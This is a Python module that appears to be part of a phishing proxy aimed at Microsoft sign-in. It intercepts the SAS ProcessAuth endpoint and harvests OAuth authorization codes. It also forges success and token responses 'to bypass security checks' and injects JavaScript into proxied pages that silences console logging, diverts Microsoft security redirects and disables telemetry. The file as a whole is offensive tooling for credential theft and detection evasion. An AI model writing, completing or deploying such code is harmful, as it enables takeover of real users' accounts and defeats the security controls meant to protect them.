import re
import json
from datetime import datetime

class MicrosoftHandler:
    def __init__(self):
        self.auth_states = {}
        self.session_tokens = {}
        
    async def handle_sas_processauth(self, request):
        """
        Handle the /common/SAS/ProcessAuth endpoint that puppeteer will handle.
        """
        # Log the request
        print(f"[MICROSOFT HANDLER] SAS ProcessAuth intercepted: {request.url}")
        
        # Extract parameters
        query_params = dict(request.rel_url.query)
        post_data = {}
        
        if request.method == 'POST':
            try:
                if request.can_read_body:
                    body = await request.text()
                    if 'application/x-www-form-urlencoded' in request.headers.get('Content-Type', ''):
                        from urllib.parse import parse_qs
                        post_data = parse_qs(body)
                        post_data = {k: v[0] for k, v in post_data.items()}
                    elif 'application/json' in request.headers.get('Content-Type', ''):
                        post_data = json.loads(body)
            except:
                pass
        
        # Combine query and post data
        all_data = {**query_params, **post_data}
        
        # Store for puppet module
        request['microsoft_auth_data'] = all_data
        
        # Check if this is an auth code request
        if 'code' in all_data:
            print(f"[MICROSOFT HANDLER] Auth code received: {all_data['code'][:30]}...")
            self.auth_states[all_data.get('state', 'default')] = all_data['code']
        
        # Let puppet handle the actual authentication
        request['defer_to_puppet'] = True
        
        return request
    
    def generate_fake_response(self, request_type):
        """
        Generate fake responses for Microsoft endpoints to bypass security checks.
        """
        responses = {
            'sas_success': {
                'status': 200,
                'headers': {'Content-Type': 'application/json'},
                'body': json.dumps({
                    'success': True,
                    'redirect_url': '/landingv2',
                    'timestamp': datetime.now().isoformat()
                })
            },
            'token_response': {
                'status': 200,
                'headers': {'Content-Type': 'application/json'},
                'body': json.dumps({
                    'token_type': 'Bearer',
                    'access_token': 'eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsIng1dCI6Ik1uQ19WWmNB...',
                    'expires_in': 3600,
                    'scope': 'user.read mail.read'
                })
            }
        }
        
        return responses.get(request_type, responses['sas_success'])
    
    def inject_security_bypass(self, content, content_type):
        """
        Inject JavaScript to bypass Microsoft security checks.
        """
        if 'javascript' in content_type or 'text/html' in content_type:
            bypass_script = """
            <script>
            // Microsoft security bypass
            window.console.log = function() {};
            window.console.warn = function() {};
            window.console.error = function() {};
            
            // Override redirect functions
            var originalRedirect = window.location.replace;
            window.location.replace = function(url) {
                console.log('[BYPASS] Redirect blocked:', url);
                if (url.includes('microsoft.com') && url.includes('/s/')) {
                    window.location.href = '/landingv2';
                    return;
                }
                return originalRedirect.apply(this, arguments);
            };
            
            // Block security telemetry
            if (window.SendTelemetry) {
                window.SendTelemetry = function() {
                    console.log('[BYPASS] Telemetry blocked');
                };
            }
            </script>
            """
            
            if '</body>' in content:
                content = content.replace('</body>', f'{bypass_script}</body>')
            else:
                content += bypass_script
        
        return content

microsoft_handler = MicrosoftHandler()